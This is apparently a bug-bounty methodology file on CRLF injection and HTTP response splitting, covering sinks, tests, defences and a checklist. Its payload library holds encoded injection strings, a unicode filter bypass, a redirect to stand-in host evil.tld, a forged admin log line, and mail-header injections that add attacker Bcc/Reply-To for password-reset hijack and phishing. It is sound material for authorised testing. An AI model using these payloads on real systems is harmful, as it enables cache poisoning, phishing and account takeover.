---
name: bb-crlf
description: "Header injection and response splitting: CR/LF into headers, cookies, logs."
---

# CRLF Injection & Response Splitting — Bug Bounty Skill

## Overview

Headers, log lines and email headers are all **line-oriented**: a carriage return and line feed ends
one field and begins the next. When untrusted input flows into one of these unescaped, an attacker who
supplies a CRLF sequence stops writing a *value* and starts writing *structure*.

- A newline in a redirect `Location` **injects a header**.
- A newline followed by a blank line and a body **splits the response** into a second message the
  attacker controls.
- A newline in a log line **forges an entry** that frames another user or hides an action.
- A newline in a mail header **adds recipients or spoofs fields**.

**The bug is not the input — it is a writer that concatenates untrusted text into a line-structured
format without rejecting the line terminators.** So the test is: find every header, log and email write
fed request data, and check whether CR and LF survive to the sink.

The severity split matters:

- **Header injection** — one forged header (a `Set-Cookie`, a cache-control override).
- **Full response splitting** — a CRLF, then a blank line, then a body, producing a second response the
  attacker controls. This is what enables reflected content and cache poisoning, and it is materially
  worse.

## Techniques & Methodology

### 1. Map every line-structured write fed untrusted input

Trace request values into three sink families:

- **Response header assignments** — especially `Location` (redirects), `Set-Cookie`, and any custom
  header built from input.
- **Log-writing calls** — paths, user agents, identifiers, and query strings written into log lines.
- **Outbound email headers** — recipients, subject, from, reply-to, cc, bcc built from user input.

For each, note whether the value goes through an API that validates it or is concatenated into a raw
string. That distinction determines whether CRLF survives.

### 2. Distinguish header injection from full splitting

Decide based on **how much of the response line structure the input reaches**:

- If the input lands in a header value and the writer allows a newline: you can add headers.
- If the input can inject a newline **and** a blank line **and** a body: you split the response.

Test for splitting specifically because that is where the impact compounds with a shared cache.

### 3. Test the injection with benign markers first

Use a marker rather than a live payload. A header injection proof is a new header appearing in the
response; a splitting proof is a controlled second response or a cache entry keyed to a marker.

Encoding layers to work through — the value may be decoded once, twice, or not at all before the write:

```
%0d%0a
%0a
%0d
%0d%0a%0d%0a          (the blank-line sequence that starts a body)
\r\n
\n
%5cr%5cn
%250d%250a            (double-encoded)
%0d%0aSet-Cookie: ... 
%0d%0aContent-Length: 0%0d%0a%0d%0aHTTP/1.1 200 OK...
```

Also test the multi-byte charset bypass, where a character whose UTF-8 encoding contains `0d`/`0a`
bytes is accepted and normalised into a real CRLF:

```
%E5%98%8A%E5%98%8D      # U+560A U+560D — their UTF-8 encodings contain 0d/0a bytes
```

That pair is the canonical unicode-CRLF primitive: a filter blocking the literal `%0d%0a` sequence
accepts it, and a later decode normalises it into a genuine line break.

**The last `Location` header wins.** Where a CRLF injects a *second* `Location`, behaviour depends on
which one the server honours — and some servers use the last:

```
?url=%0D%0ALocation:http://evil.tld%0D%0A%0D%0A
```

Test both orderings (injected-before and injected-after the legitimate header) and check which redirect
the client actually follows.

### 4. Follow the consumer of the injected line

The injected structure only matters if something acts on it:

- **A split response** matters when a **shared cache** stores it or a browser renders the injected
  content — this is the path to stored XSS for all users on the key.
- **A forged cookie** matters when the application trusts it.
- **A forged log entry** matters when an operator, a dashboard, or a downstream parser trusts the log.
- **An injected mail header** matters when the MTA acts on it (extra recipients, spoofed sender).

### 5. Check the defence that holds

- The writer **rejects CR and LF** (a validating header API, not a raw string).
- Input is **encoded before the write**, and the writer does not decode it again.
- Newlines are **neutralised in log fields** regardless of who reads the logs.
- Outbound mail fields are validated as single-line values.

Confirm that CR and LF cannot reach the sink *decoded* — "we URL-encode the value" is only true if the
encoding happens before the write and survives to it.

## Payload / Script Library

Line-terminator encodings to work through:

```
%0d%0a
%0a
%0d
%0d%0a%0d%0a
%5cr%5cn
%250d%250a
%E5%98%8A%E5%98%8D          # unicode pair whose UTF-8 bytes contain 0d/0a
```

Log-injection shape — forge a log line through a header that reaches the access log:

```
User-Agent: normal%0D%0A127.0.0.1 - admin [date] "GET /admin" 200
```

The injected line reads as a legitimate admin request from localhost, which is the point: an operator,
a dashboard, or a downstream log parser will believe it.

Overriding a redirect with a second `Location`:

```
?url=%0D%0ALocation:http://evil.tld%0D%0A%0D%0A
```

A split-response construction (marker form):

```
%0d%0aContent-Length: 0%0d%0a%0d%0aHTTP/1.1 200 OK%0d%0aContent-Type: text/html%0d%0a%0d%0a<MARKER>
```

Header injection into a redirect:

```
/login?next=%0d%0aSet-Cookie:%20marker=injected
```

Mail-header injection via a subject or recipient field:

```
subject=Hello%0d%0aBcc:attacker@evil.tld
from=victim@target.tld%0d%0aReply-To:attacker@evil.tld
```

The five impacts worth testing once CRLF survives:

```
1. Spam relay            - inject Bcc to relay mass mail through the target's SMTP
2. Phishing              - modify From / Reply-To to appear to originate from the target
3. Password-reset hijack - inject CC into the reset flow to receive the reset token
4. Content override      - inject MIME Content-Type to replace the body with phishing content
5. Internal mail abuse   - send to internal addresses not normally reachable
```

## Tools

- **Burp Suite** — Repeater for injecting the encoded terminators and reading the raw response; the
  proxy history to find every place a header is built from input.
- **`curl --path-as-is`** — to keep the encoded sequences from being normalised by the client.
- **A raw socket / `nc`** — when you need to see exactly which bytes reached the wire.
- **An email you control** — to receive injected mail headers and prove the mail-surface variant.
- **A cache-status readout** — to confirm a split response was stored (see the cache file).
- **A log viewer or an OOB listener** — to confirm a forged log line or a dangling-markup leak.

## Testing Checklist

- [ ] Enumerate every response header built from request input (`Location`, `Set-Cookie`, custom).
- [ ] Enumerate every log-writing call fed request data.
- [ ] Enumerate every outbound email header built from input.
- [ ] Test each encoding layer (`%0d%0a`, double-encoded, `\r\n`, multi-byte).
- [ ] Determine whether the result is header injection or full response splitting.
- [ ] Confirm splitting with a marker second response or a cache entry keyed to a marker.
- [ ] Test mail-header injection (extra recipients, spoofed From/Reply-To).
- [ ] Test log injection (a forged line framing another user).
- [ ] Check whether the writer rejects CR/LF or concatenates a raw string.
- [ ] Confirm the encoding is applied before the write and not decoded afterwards.

## Notes & Edge Cases

- **"Our framework builds the headers" is only a defence if that API rejects CR and LF.** Confirm it —
  a hand-built header or a permissive interface elsewhere on the path may not.
- **"It's only a redirect parameter"** misses the point: a newline in a `Location` is line-structured
  input into a header sink, which is header injection or splitting.
- **"Logs are internal" is not a control.** A forged log line misleads operators and can inject into a
  downstream parser or dashboard. Encode newlines in untrusted log fields regardless.
- **URL-encoding helps only if it is applied before the write and not undone.** Confirm the CR and LF
  cannot reach the sink *decoded* — that is the actual test.
- **A newline in a mail subject can add headers and recipients.** Validate every mail field built from
  input, not just the recipient.
- **Response splitting is the high-severity form.** If the sink allows a blank line and a body, a shared
  cache turns it into stored XSS for every user of that key — escalate and say so.
- **Multi-byte charset tricks still work.** A character whose encoded bytes include `0d`/`0a` can be
  normalised into a real line terminator; test the non-ASCII variants, not just the ASCII sequences.
- **Dangling markup is the sibling technique.** When a URL is truncated in an email or page, an
  unterminated attribute can leak the remainder (including a token) to the attacker's server.
- **Test on an isolated instance where possible.** A confirmed split can affect other users through a
  shared cache, so keep probes benign and scoped.
